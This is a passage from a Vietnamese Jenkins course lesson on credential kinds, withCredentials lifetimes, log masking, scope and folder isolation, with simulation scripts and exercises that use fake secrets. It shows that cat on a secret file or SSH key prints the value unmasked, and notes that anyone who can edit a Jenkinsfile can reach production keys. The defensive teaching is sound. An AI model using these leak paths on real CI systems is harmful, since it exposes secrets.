  const che = (chu) =&gt; chu.replaceAll(pass, '****').replaceAll(tepEnv, '****');

  console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn credentials-binding-plugin');
  console.log('== bước trong khối');
  console.log(che(await chay(day('dung.sh'), ws, trong)).replace(/^/gm, '  '));

  // ra khỏi khối: xoá tệp tạm ngay, không đợi hết build
  fs.rmSync(khoTam, { recursive: true, force: true });
  console.log('== ra khỏi khối');
  console.log(&#96;  tệp tạm của credential còn: &#36;{fs.existsSync(tepEnv) ? 'CÓ' : 'KHÔNG'}&#96;);

  console.log('== bước ngoài khối (môi trường không còn biến)');
  console.log(che(await chay(day('sau.sh'), ws, goc)).replace(/^/gm, '  '));

  const sao = fs.readFileSync(path.join(ws, 'ban-sao.env'), 'utf8');
  console.log(&#96;  bản sao do bước tự tạo còn nguyên khoá: &#36;{sao.includes(khoaApp) ? 'CÓ' : 'KHÔNG'}&#96;);
} finally {
  clearTimeout(hen);
  may.close();
  fs.rmSync(ws, { recursive: true, force: true });
  fs.rmSync(khoTam, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 02-vong-doi-binding.mjs</code>. Output chạy thật trên máy soạn:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn credentials-binding-plugin
== bước trong khối
  mật khẩu registry: ****
  registry trả HTTP 200
  đường dẫn tệp: ****
  số dòng trong tệp: 2
  APP_KEY=khoa-bia-khong-duoc-che
  MODE=lab
== ra khỏi khối
  tệp tạm của credential còn: KHÔNG
== bước ngoài khối (môi trường không còn biến)
  REG_PSW ngoài khối: &lt;không có&gt;
  ENV_FILE ngoài khối: &lt;không có&gt;
  ban-sao.env còn trong workspace, số dòng: 2
  bản sao do bước tự tạo còn nguyên khoá: CÓ</div>
<p>Đọc ba điều. Một: <code>registry trả HTTP 200</code> trong khi mật khẩu và đường dẫn tệp chỉ hiện <code>****</code>, tức chương trình vẫn dùng được giá trị thật. Hai: <code>cat</code> in nguyên dòng <code>APP_KEY=khoa-bia-khong-duoc-che</code>. Che log so khớp với giá trị của biến (ở đây là đường dẫn), không so với thứ nằm trong tệp. Ba: vừa ra khỏi khối thì tệp tạm đã bị xoá và biến biến mất, nhưng <code>ban-sao.env</code> do chính bước tạo ra vẫn còn nguyên khoá. Jenkins không biết bạn đã chép đi đâu.</p>
<table>
<thead><tr><th>Lệnh trong khối</th><th>Log hiện gì</th><th>Vì sao</th></tr></thead>
<tbody>
<tr><td><code>echo "&#36;REG_PSW"</code></td><td><code>****</code></td><td>Giá trị của biến bí mật</td></tr>
<tr><td><code>echo "&#36;ENV_FILE"</code></td><td><code>****</code></td><td>Đường dẫn là giá trị của biến</td></tr>
<tr><td><code>cat "&#36;ENV_FILE"</code></td><td>Nguyên nội dung tệp</td><td>Nội dung tệp không nằm trong danh sách che</td></tr>
</tbody>
</table>
<p>Khoá SSH cũng vậy: <code>cat "&#36;SSH_KEY"</code> in ra chính khoá riêng. Còn tên người dùng có bị che hay không là tuỳ credential có được đánh dấu coi tên người dùng là bí mật.</p>
<p>Mô phỏng <strong>giữ đúng</strong>: biến chỉ sống trong khối, secret file đưa vào bằng đường dẫn, tệp tạm bị xoá khi khối kết thúc, giá trị của biến bí mật bị che còn nội dung tệp thì không. Nó <strong>bỏ qua</strong>: vị trí thư mục tạm thật của Jenkins, các dạng che khác của plugin, và Windows.</p>
<p>Trang tham chiếu step viết tệp bị xoá "when the build completes" (khi build xong). Mã nguồn của plugin (<code>BindingStep</code>) lại dọn ngay khi khối <code>withCredentials</code> trong Pipeline kết thúc; bài này theo mã nguồn.</p>
<div class="callout warn"><p><strong>Ba cảnh báo trong tài liệu của step này.</strong> (1) Máy có nhiều executor (chỗ chạy build song song): build khác đang chạy cùng máy có thể đọc được tệp bí mật. (2) Gọi <code>withCredentials</code> bên trong <code>dir()</code> (đổi thư mục làm việc) có thể đặt tệp bí mật ở chỗ người duyệt workspace (thư mục làm việc của job) nhìn thấy; hãy để <code>withCredentials</code> ở ngoài <code>dir()</code>. (3) Trên Linux, tiến trình khác chạy cùng tài khoản đọc được biến môi trường.</p></div>

<h3>Cách ngắn hơn: credentials() trong environment, và sshagent</h3>
<p>Pipeline declarative (kiểu khai báo, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-1-cau-truc">bài 2.1</a>) có hàm <code>credentials()</code> dùng trong <code>environment</code>. Lưu thành <code>Jenkinsfile.env</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Day anh') {
      environment {
        REGISTRY = credentials('labflow-registry')
      }
      steps {
        sh '''
          printf %s "$REGISTRY_PSW" |
            docker login registry.example.invalid -u "$REGISTRY_USR" --password-stdin
        '''
      }
    }
    stage('Deploy') {
      steps {
        sshagent(credentials: ['labflow-vps-key']) {
          sh 'ssh deploy@vps.example.invalid ./deploy.sh'
        }
      }
    }
  }
}</code></pre>
<p>(Không chạy trong bài — cần Jenkins, Docker và một máy chủ thật; tên miền <code>.invalid</code> cố ý không tồn tại.)</p>
<ul>
<li>Với loại tên và mật khẩu, một dòng <code>REGISTRY = credentials(…)</code> tạo <strong>ba biến</strong>: <code>REGISTRY</code> (dạng <code>tên:mật-khẩu</code>), <code>REGISTRY_USR</code> và <code>REGISTRY_PSW</code>.</li>
<li>Theo trang Pipeline Syntax (mục <code>environment</code>), <code>credentials()</code> hỗ trợ <strong>bốn loại: Secret text, Username and password, Secret file, SSH with Private Key</strong>. Với khoá SSH, ví dụ <code>KEY = credentials('labflow-vps-key')</code>: <code>KEY</code> giữ đường dẫn tệp khoá tạm, <code>KEY_USR</code> là tên người dùng, <code>KEY_PSW</code> là passphrase. Chứng chỉ thì dùng <code>withCredentials</code> (Snippet Generator, công cụ sinh đoạn mã trong Jenkins, viết giúp bạn).</li>
<li><code>environment</code> đặt ở đầu <code>pipeline</code> thì <strong>mọi stage</strong> thấy; đặt trong một <code>stage</code> thì chỉ stage đó. Hãy đặt ở stage.</li>
<li><code>sshagent</code> (cần plugin SSH Agent, và agent phải có lệnh <code>ssh-agent</code>) nạp khoá vào một tiến trình giữ khoá, để <code>ssh</code> dùng mà bạn không phải cầm đường dẫn tệp. Nó chỉ nhận credential loại khoá riêng.</li>
</ul>
<p>Đừng tắt kiểm tra khoá máy chủ (<code>StrictHostKeyChecking=no</code>) để "cho chạy được". Như thế <code>ssh</code> chấp nhận cả một máy giả đứng giữa. Ghi sẵn khoá của máy chủ vào <code>known_hosts</code>.</p>
<p>Khi tự gọi <code>ssh -i</code>, hãy đặt biến trong ngoặc kép. Hai tệp <code>nhap-nhay.sh</code> và <code>da-sua.sh</code> chỉ khác nhau chỗ đó (và một tuỳ chọn <code>IdentitiesOnly</code>):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Bản của người vội: biến đường dẫn không đặt trong ngoặc kép.
ssh -i $SSH_KEY "$SSH_USER@vps.example.invalid" true</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
ssh -i "$SSH_KEY" -o IdentitiesOnly=yes "$SSH_USER@vps.example.invalid" true</code></pre>
<p>Công cụ <strong>shellcheck</strong> (soát lỗi script shell) chạy thật trên máy soạn, kèm việc đọc lại <code>kho.yaml</code> sẽ dùng ở mục sau (tệp <code>03-kiem.mjs</code>, tắt cảnh báo SC2154 vì các biến do Jenkins đặt):</p>
<pre><code class="language-javascript">// Chạy THẬT shellcheck trên các script của bài, và đọc lại kho.yaml bằng js-yaml.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const thuMuc = fileURLToPath(new URL('.', import.meta.url));
const d = yaml.load(fs.readFileSync(new URL('kho.yaml', import.meta.url), 'utf8'));
console.log(&#96;kho.yaml đọc được, khoá cấp cao: &#36;{Object.keys(d).join(', ')}&#96;);

for (const tep of ['dung.sh', 'sau.sh', 'da-sua.sh', 'nhap-nhay.sh']) {
  // SSH_KEY, SSH_USER... do Jenkins đặt: tắt cảnh báo "biến chưa gán" (SC2154)
  const r = spawnSync('shellcheck', ['-e', 'SC2154', '-f', 'gcc', tep], { cwd: thuMuc, encoding: 'utf8' });
  console.log(&#96;shellcheck &#36;{tep}: mã thoát &#36;{r.status}&#96;);
  if (r.stdout.trim()) console.log(r.stdout.trimEnd().replace(/^/gm, '  '));
}</code></pre>
<div class="out">kho.yaml đọc được, khoá cấp cao: kho, jobs
shellcheck dung.sh: mã thoát 0
shellcheck sau.sh: mã thoát 0
shellcheck da-sua.sh: mã thoát 0
shellcheck nhap-nhay.sh: mã thoát 1
  nhap-nhay.sh:3:8: note: Double quote to prevent globbing and word splitting. [SC2086]</div>

<h3>Phạm vi: System và Global</h3>
<p><strong>Scope</strong> (phạm vi) trả lời: ai được dùng bản ghi này.</p>
<table>
<thead><tr><th>Phạm vi</th><th>Ai dùng được</th><th>Ví dụ</th><th>Tạo được ở đâu</th></tr></thead>
<tbody>
<tr><td><strong>System</strong> (hệ thống)</td><td>Chính Jenkins; <strong>job không dùng được</strong></td><td>Khoá SSH để nối agent, tài khoản gửi email</td><td>Chỉ kho ở gốc (kho System)</td></tr>
<tr><td><strong>Global</strong> (toàn cục)</td><td>Nơi chứa nó <strong>và mọi thứ nằm bên dưới</strong></td><td>Token mà pipeline cần</td><td>Kho gốc, và kho của folder</td></tr>
</tbody>
</table>
<p>Chữ "Global" dễ gây hiểu lầm. Đặt trong kho gốc thì đúng là cả Jenkins thấy. Đặt trong kho của folder <code>doi-web</code> thì "global" chỉ có nghĩa là <em>toàn bộ bên trong <code>doi-web</code></em>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — để khoá nối agent ở phạm vi Global cho "tiện".</strong> Khi đó mọi pipeline gọi được nó theo ID, kể cả job build nhánh lạ, và lấy được chìa vào chính các máy build. Cách tránh: thứ chỉ Jenkins cần thì đặt System.</p></div>
<div class="callout warn"><p><strong>Domain không phải hàng rào.</strong> Domain (miền, ngăn trong kho) giúp lọc credential theo nơi dùng. Tài liệu của plugin Credentials nói domain <em>không</em> nhằm hạn chế quyền truy cập. Muốn hạn chế, đặt credential vào đúng folder.</p></div>

<h3>Folder để tách đội</h3>
<p>Folder là một ngăn chứa job (cần plugin Folders). Mỗi folder có kho credential riêng. Theo trang bảo mật của Jenkins: credential của folder chỉ dùng được cho pipeline chạy từ folder đó, và nên định nghĩa mỗi credential ở <strong>tầng thấp nhất có thể</strong>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Gốc (/)</span><span class="lz-v">agent-ssh-key (System: job không dùng được) · cty-npm-token (Global: mọi job)</span></div>
<div class="lz-layer"><span class="lz-k">/doi-web</span><span class="lz-v">labflow-registry — job trong doi-web và folder con thấy</span></div>
<div class="lz-layer"><span class="lz-k">/doi-web/prod</span><span class="lz-v">labflow-vps-key, labflow-env — chỉ job trong prod thấy</span></div>
<div class="lz-layer"><span class="lz-k">/doi-mobile</span><span class="lz-v">mobile-sign-pass — đội web không thấy, và ngược lại</span></div>
</div>
<p>Nhìn theo đường đi: job đứng ở đâu thì tìm ở folder của nó, rồi folder cha, cho tới gốc. <strong>Không bao giờ nhìn xuống folder con hay sang folder anh em.</strong> Chương trình <code>01-ai-thay-gi.mjs</code> áp đúng quy tắc đó lên tệp <code>kho.yaml</code> (cần <code>npm install js-yaml@4</code> trong <code>b42</code>):</p>
<pre><code class="language-yaml"># Sơ đồ kho credential của một công ty giả. CHỈ có tên và loại, không có giá trị.
kho:
  - noi: /
    credentials:
      - { id: agent-ssh-key, loai: ssh, scope: system }
      - { id: cty-npm-token, loai: secret-text, scope: global }
  - noi: /doi-web
    credentials:
      - { id: labflow-registry, loai: username-password, scope: global }
  - noi: /doi-web/prod
    credentials:
      - { id: labflow-vps-key, loai: ssh, scope: global }
      - { id: labflow-env, loai: secret-file, scope: global }
  - noi: /doi-mobile
    credentials:
      - { id: mobile-sign-pass, loai: secret-text, scope: global }
jobs:
  - ten: /doi-web/labflow-pr
    xin:
      - { id: cty-npm-token, binding: string }
      - { id: labflow-registry, binding: usernamePassword }
      - { id: labflow-vps-key, binding: sshUserPrivateKey }
  - ten: /doi-web/prod/labflow-deploy
    xin:
      - { id: labflow-registry, binding: usernamePassword }
      - { id: labflow-vps-key, binding: sshUserPrivateKey }
      - { id: labflow-env, binding: string }
  - ten: /doi-mobile/app-build
    xin:
      - { id: labflow-registry, binding: usernamePassword }
      - { id: agent-ssh-key, binding: sshUserPrivateKey }
      - { id: mobile-sign-pass, binding: string }</code></pre>
<pre><code class="language-javascript">// MÔ PHỎNG: job nào nhìn thấy credential nào, và binding có hợp loại không.
import fs from 'node:fs';
import yaml from 'js-yaml';

const { kho, jobs } = yaml.load(fs.readFileSync(new URL('kho.yaml', import.meta.url), 'utf8'));
const hopLoai = {
  string: 'secret-text',
  usernamePassword: 'username-password',
  file: 'secret-file',
  sshUserPrivateKey: 'ssh',
};

// các nơi một job được tìm: folder chứa nó, rồi folder cha, ... tới gốc "/"
function toTien(job) {
  const phan = job.split('/').filter(Boolean).slice(0, -1);
  const ds = phan.map((_, i) =&gt; '/' + phan.slice(0, phan.length - i).join('/'));
  return [...ds, '/'];
}

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo credentials-plugin, docs/user.adoc');
for (const job of jobs) {
  console.log(&#96;== job &#36;{job.ten}&#96;);
  const noiThay = toTien(job.ten);
  for (const { id, binding } of job.xin) {
    const thay = kho
      .filter((k) =&gt; noiThay.includes(k.noi))
      .flatMap((k) =&gt; k.credentials.filter((c) =&gt; c.id === id).map((c) =&gt; ({ ...c, noi: k.noi })));
    const dung = thay.filter((c) =&gt; c.scope === 'global');
    let ket;
    if (thay.length === 0) ket = 'KHÔNG THẤY (không nằm trên đường từ job lên gốc)';
    else if (dung.length === 0) ket = 'KHÔNG DÙNG ĐƯỢC (phạm vi system, job không được dùng)';
    else if (dung.length &gt; 1) ket = 'TRÙNG ID ở nhiều tầng, đổi tên đi';
    else if (dung[0].loai !== hopLoai[binding]) ket = &#96;SAI LOẠI: kho là &#36;{dung[0].loai}, binding đòi &#36;{hopLoai[binding]}&#96;;
    else ket = &#96;được, lấy từ &#36;{dung[0].noi}&#96;;
    console.log(&#96;  &#36;{binding}(&#36;{id}): &#36;{ket}&#96;);
  }
}</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo credentials-plugin, docs/user.adoc
== job /doi-web/labflow-pr
  string(cty-npm-token): được, lấy từ /
  usernamePassword(labflow-registry): được, lấy từ /doi-web
  sshUserPrivateKey(labflow-vps-key): KHÔNG THẤY (không nằm trên đường từ job lên gốc)
== job /doi-web/prod/labflow-deploy
  usernamePassword(labflow-registry): được, lấy từ /doi-web
  sshUserPrivateKey(labflow-vps-key): được, lấy từ /doi-web/prod
  string(labflow-env): SAI LOẠI: kho là secret-file, binding đòi secret-text
== job /doi-mobile/app-build
  usernamePassword(labflow-registry): KHÔNG THẤY (không nằm trên đường từ job lên gốc)
  sshUserPrivateKey(agent-ssh-key): KHÔNG DÙNG ĐƯỢC (phạm vi system, job không được dùng)
  string(mobile-sign-pass): được, lấy từ /doi-mobile</div>
<p>Bốn kiểu kết quả xấu ở đây đáng thuộc lòng:</p>
<ul>
<li><code>labflow-pr</code> xin khoá VPS: <strong>không thấy</strong>, vì khoá nằm ở folder con <code>prod</code>. Đây là điều bạn <em>muốn</em>.</li>
<li><code>labflow-deploy</code> gọi <code>string</code> lên một Secret file: <strong>sai loại</strong>.</li>
<li><code>app-build</code> xin registry của đội web: không thấy, vì đó là folder anh em.</li>
<li><code>app-build</code> xin khoá nối agent: <strong>phạm vi system</strong>.</li>
</ul>
<p>Mô phỏng bỏ qua: quyền của người dùng, domain, kho credential cá nhân của từng người, plugin chạy build dưới danh tính người bấm.</p>
<div class="callout warn"><p><strong>Trùng ID: Jenkins không cứu bạn.</strong> Jenkins thật không báo lỗi trùng này; nó lặng lẽ lấy một trong hai bản, nên bạn có thể dùng nhầm bí mật mà build vẫn xanh. Dòng <code>TRÙNG ID</code> là cảnh báo của riêng mô phỏng. Ví dụ: kho gốc và folder <code>doi-web</code> cùng có <code>labflow-registry</code> nhưng khác tài khoản; job vẫn đăng nhập được, chỉ có thể là bằng tài khoản bạn không định dùng. Cách tránh: mỗi ID chỉ đặt ở một tầng.</p></div>
<div class="callout danger"><p><strong>Góc kẻ xấu: folder chỉ chặn job ở ngoài, không chặn người sửa được job ở trong.</strong> Ai đẩy được một thay đổi Jenkinsfile mà job trong <code>prod</code> sẽ chạy, người đó dùng được khoá trong <code>prod</code>. Vì vậy folder production không nên chứa job multibranch (tự build mọi nhánh) hay job build pull request, chỉ chứa job deploy từ nhánh đã được bảo vệ. Quyền sửa job và quyền tạo credential theo folder học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">bài 5.5</a>; cô lập máy chạy ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>.</p></div>
<p><strong>Sự cố có thật:</strong> theo trang cập nhật bảo mật của Codecov (2021), script Bash Uploader mà nhiều pipeline tải về chạy đã bị sửa để gửi biến môi trường của CI ra ngoài; khách hàng được yêu cầu đổi bí mật. Áp vào đây: mọi biến bạn đang gắn đều nằm trong tầm của mọi lệnh chạy trong khối. <code>environment</code> ở đầu pipeline nghĩa là script tải từ mạng ở stage test cũng cầm khoá deploy. Gắn muộn, gắn hẹp, đóng sớm.</p>

<h3>Đối chiếu ba nền</h3>
<table>
<thead><tr><th>Ý</th><th>Jenkins</th><th>GitHub Actions</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Dạng bí mật</td><td>Nhiều loại có cấu trúc</td><td>Secret là chuỗi</td><td>Biến kiểu Variable hoặc File</td></tr>
<tr><td>Chia tầng</td><td>Gốc, folder, folder con</td><td>Tổ chức, repo, environment</td><td>Instance, group, project</td></tr>
<tr><td>Đưa vào bước</td><td><code>withCredentials</code>, <code>credentials()</code></td><td><code>&#36;{{ secrets.TEN }}</code> trong <code>env</code> hoặc <code>with</code></td><td>Biến môi trường của job</td></tr>
</tbody>
</table>
<p>Biến của GitLab học kỹ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>.</p>

<h3>Làm trên Jenkins lab của bạn</h3>
<p>Dùng toàn giá trị <strong>giả</strong>. Tạo khoá SSH và tệp env để tập:</p>
<pre><code class="language-bash">mkdir -p gia &amp;&amp; cd gia
ssh-keygen -t ed25519 -N '' -C khoa-tap -f ./khoa-tap
printf 'APP_KEY=gia-tri-bia-ra&#92;nMODE=lab&#92;n' &gt; labflow.env</code></pre>
<p>Nếu credential <code>labflow-thu-token</code> của bài 4.1 vẫn còn ở kho gốc, xoá nó trước để không trùng ID.</p>
<p>Trên giao diện: New Item → Folder, đặt tên <code>doi-web</code>. Mở folder, vào mục Credentials của nó, chọn kho gắn với folder, domain Global, Add Credentials bốn lần:</p>
<table>
<thead><tr><th>ID</th><th>Kind</th><th>Nhập gì</th></tr></thead>
<tbody>
<tr><td><code>labflow-registry</code></td><td>Username with password</td><td><code>robot-ci</code> và một mật khẩu bịa</td></tr>
<tr><td><code>labflow-thu-token</code></td><td>Secret text</td><td><code>chuoi-gia-de-hoc</code></td></tr>
<tr><td><code>labflow-env</code></td><td>Secret file</td><td>Tải lên <code>gia/labflow.env</code></td></tr>
<tr><td><code>labflow-vps-key</code></td><td>SSH Username with private key</td><td>Username <code>deploy</code>, dán nội dung <code>gia/khoa-tap</code></td></tr>
</tbody>
</table>
<p>Tạo job Pipeline <strong>bên trong</strong> <code>doi-web</code>, dán <code>Jenkinsfile.bon-loai</code>, bấm Build. Rồi tạo thêm một job y hệt <strong>ở ngoài</strong> folder và Build.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> job trong folder xanh; log có dòng <code>registry: du hai bien</code>, một con số bằng độ dài token, số dòng khác rỗng của tệp env (2), dòng <code>khoa SSH doc duoc</code> (nếu agent có <code>ssh-keygen</code>), và dòng ngoài khối ghi <code>khong co</code>. Job ngoài folder đỏ, thông báo nêu ID không tìm thấy. <strong>Đạt khi:</strong> cùng một Jenkinsfile, chỉ khác chỗ đứng, cho hai kết quả đó. Xong thì xoá bốn credential và khoá tập.</p></div>

<h3>Nếu… thì sao?</h3>
<ul>
<li><strong>Nếu</strong> chuyển một job sang folder khác? Nó mất đường tới credential của folder cũ. Trước khi chuyển, liệt kê ID mà Jenkinsfile gọi.</li>
<li><strong>Nếu</strong> hai đội cùng cần một token? Đừng chép hai bản (đổi khoá sẽ sót một). Đặt ở folder cha chung gần nhất, và chấp nhận rằng mọi job dưới đó thấy.</li>
<li><strong>Nếu</strong> mỗi môi trường một khoá? Đặt hai folder <code>staging</code> và <code>prod</code>, hoặc hai ID có hậu tố môi trường. Hai folder rõ hơn vì sai chỗ là thấy ngay.</li>
<li><strong>Nếu</strong> agent chạy Windows? Cú pháp đọc biến trong <code>bat</code> hoặc <code>powershell</code> khác <code>sh</code>. Dùng Snippet Generator và tài liệu của step, đừng chép nguyên dòng <code>sh</code>.</li>
</ul>

<h3>Với cuongthai.com thì sao?</h3>
<div class="note-ct"><p>Hiện nay bí mật của cuongthai.com nằm trong tệp <code>.env</code> trên VPS; ảnh được build ở máy nhà, deploy bằng script chạy tay, GitHub Actions chủ yếu lo lint và kiểm kiểu. Nếu một ngày đưa việc đó lên Jenkins, bạn đã biết cách dịch: tài khoản đẩy ảnh là Username with password, khoá để vào VPS là khoá SSH riêng cho deploy, tệp <code>.env</code> (nếu pipeline thật sự phải cầm) là Secret file. Nhưng với một người, một VPS thì để <code>.env</code> nằm yên trên máy chủ và không đưa cho CI vẫn là cách gọn hơn. Phạm vi và folder đáng công khi có nhiều người, nhiều đội, và có người không được chạm production.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Mỗi khách hàng hay dự án một folder; trong đó tách <code>prod</code> khỏi phần build và test. Ở công ty outsourcing, khoá của khách này không được để job của khách khác nhìn thấy.</li>
<li>Rất ít người có quyền <em>Credentials &gt; Create</em>; trang bảo mật Jenkins khuyên siết chặt quyền này.</li>
<li>ID theo quy ước <code>dựán-môitrường-việc</code>, không đặt trùng giữa các tầng.</li>
<li>Thay đổi Jenkinsfile được review, nhất là dòng thêm <code>credentialsId</code> mới.</li>
<li>Intern hay được giao "pipeline đỏ sau khi chuyển job". Cách tra: đọc ID trong log, xem job đang ở folder nào, đi ngược lên gốc xem ID có trên đường không, rồi so Kind với binding.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/fresher) "Jenkins có những loại credential nào, bạn dùng loại nào cho khoá SSH?"</strong> Trả lời mẫu: "Secret text, Username with password, Secret file, SSH Username with private key, Certificate. Khoá SSH dùng đúng loại SSH, gọi bằng <code>sshUserPrivateKey</code> hoặc <code>sshagent</code>." Hỏi tiếp: <em>vì sao không dán khoá vào Secret text?</em> Vì khoá nhiều dòng dễ hỏng, và <code>ssh</code> cần một tệp. Lỗi hay gặp: trả lời "cứ lưu thành biến môi trường".</p>
<p><strong>2. (Intern/fresher) "<code>credentials()</code> và <code>withCredentials</code> khác nhau thế nào?"</strong> Trả lời mẫu: "<code>credentials()</code> viết trong <code>environment</code> của declarative, sống cả stage hoặc cả pipeline, hỗ trợ ít loại hơn. <code>withCredentials</code> là một step, bọc đúng đoạn cần, hỗ trợ nhiều binding." Hỏi tiếp: <em>vì sao muốn phạm vi hẹp?</em> Để ít lệnh chạm được bí mật. Lỗi hay gặp: nói hai cách giống hệt nhau.</p>
<p><strong>3. (1–2 năm) "Làm sao để đội A không dùng được khoá của đội B?"</strong> Trả lời mẫu: "Credential đặt trong kho folder của từng đội, phân quyền theo folder, không để khoá đội ở kho gốc." Hỏi tiếp: <em>domain có làm được việc đó không?</em> Không, domain không phải cơ chế hạn chế truy cập. Lỗi hay gặp: chỉ đề nghị đặt tên ID khó đoán.</p>
<p><strong>4. (3+ năm) "Folder đã tách rồi, còn đường nào lấy được khoá production?"</strong> Trả lời mẫu: "Người sửa được Jenkinsfile hay cấu hình job trong folder đó, thư viện phụ thuộc chạy trong khối, build khác cùng máy đọc tệp tạm, quản trị viên Jenkins. Chặn bằng review và nhánh bảo vệ, agent riêng một executor hoặc dùng một lần, gắn hẹp, quyền quản trị tối thiểu." Hỏi tiếp: <em>thứ gì folder không giải quyết?</em> Bí mật dài hạn; đó là chuyện của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">bài 4.4</a>. Lỗi hay gặp: nói "Jenkins mã hoá nên không ai lấy được".</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node 01-ai-thay-gi.mjs</code>. Trước khi đọc output, tự đoán kết quả từng dòng.</li>
<li>Trong <code>kho.yaml</code>, sửa dòng cuối cùng của job <code>labflow-deploy</code> từ <code>binding: string</code> thành <code>binding: file</code> rồi chạy lại.</li>
<li>Thêm vào kho gốc một dòng <code>- { id: labflow-registry, loai: username-password, scope: global }</code> (ai đó "chép cho tiện"). Chạy lại, giải thích vì sao mô phỏng báo trùng cho đội web còn đội mobile lại dùng được. Lưu ý: Jenkins thật không báo lỗi trùng này; nó lặng lẽ lấy một trong hai bản, nên bạn có thể dùng nhầm bí mật mà build vẫn xanh. Dòng <code>TRÙNG ID</code> là cảnh báo của riêng mô phỏng, đội web không hề mất quyền dùng.</li>
<li>Tự dọn bản sao: thêm <code>rm -f ban-sao.env</code> vào cuối <code>sau.sh</code>. Trong <code>02-vong-doi-binding.mjs</code>, thay hai dòng cuối của khối <code>try</code> (đọc <code>ban-sao.env</code> rồi in) bằng <code>console.log(&#96;  bản sao còn: &#36;{fs.existsSync(path.join(ws, 'ban-sao.env')) ? 'CÓ' : 'KHÔNG'}&#96;);</code>, rồi chạy.</li>
<li>Làm phần "Jenkins lab" nếu máy đã chạy Jenkins.</li>
</ol>
<p><strong>Đạt khi:</strong> sau bước 2, dòng <code>labflow-env</code> ghi <code>được, lấy từ /doi-web/prod</code>; sau bước 3, hai job của <code>doi-web</code> báo <code>TRÙNG ID</code> và <code>app-build</code> ghi <code>được, lấy từ /</code>. Sau bước 4, dòng cuối ghi <code>bản sao còn: KHÔNG</code>.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Kind (loại credential)</span><span class="v">Quyết định ô nhập liệu và binding dùng để lấy ra.</span></div>
<div class="kv"><span class="k">Binding (phép gắn)</span><span class="v">Cách đưa một credential thành biến môi trường hoặc tệp tạm.</span></div>
<div class="kv"><span class="k">withCredentials (bước mượn bí mật)</span><span class="v">Gắn credential chỉ trong cặp ngoặc của nó.</span></div>
<div class="kv"><span class="k">Scope (phạm vi)</span><span class="v">System cho chính Jenkins; Global cho nơi chứa và mọi thứ bên dưới.</span></div>
<div class="kv"><span class="k">Folder (thư mục chứa job)</span><span class="v">Có kho credential riêng, dùng để tách đội và môi trường.</span></div>
<div class="kv"><span class="k">Private key (khoá riêng)</span><span class="v">Nửa bí mật của cặp khoá SSH; ai giữ nó là đăng nhập được.</span></div>
<div class="kv"><span class="k">ssh-agent (tiến trình giữ khoá)</span><span class="v">Giữ khoá trong bộ nhớ để lệnh ssh dùng.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Chọn Kind theo hình dạng bí mật: chuỗi, cặp tên và mật khẩu, tệp, khoá SSH.</li>
<li><code>file</code> và <code>sshUserPrivateKey</code> đưa cho bạn đường dẫn, không phải nội dung; nội dung tệp không được che trong log.</li>
<li><code>withCredentials</code> giới hạn biến trong khối, nhưng không thu lại thứ lệnh đã chép đi.</li>
<li>System dành cho Jenkins; Global là "nơi này và mọi thứ bên dưới".</li>
<li>Job chỉ tìm từ folder của nó ngược lên gốc; đặt credential ở tầng thấp nhất có thể.</li>
<li>Folder không chặn được người sửa được job nằm bên trong nó.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Các loại, hai phạm vi, miền mặc định và luật về ID.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Pipeline step reference — Credentials Binding</span><span class="lc-sub">Mọi binding, tên tham số và các cảnh báo về tệp tạm.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Mục Handling credentials: credentials(), biến _USR và _PSW, nội suy chuỗi.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins security — Credentials</span><span class="lc-sub">Đặt mỗi credential ở tầng thấp nhất; siết người được tạo.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/credentials-plugin/blob/master/docs/user.adoc" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Credentials plugin — user guide</span><span class="lc-sub">Kho, phạm vi System và Global, kho của folder, vì sao domain không hạn chế quyền.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/ssh-agent/" target="_blank" rel="noopener">
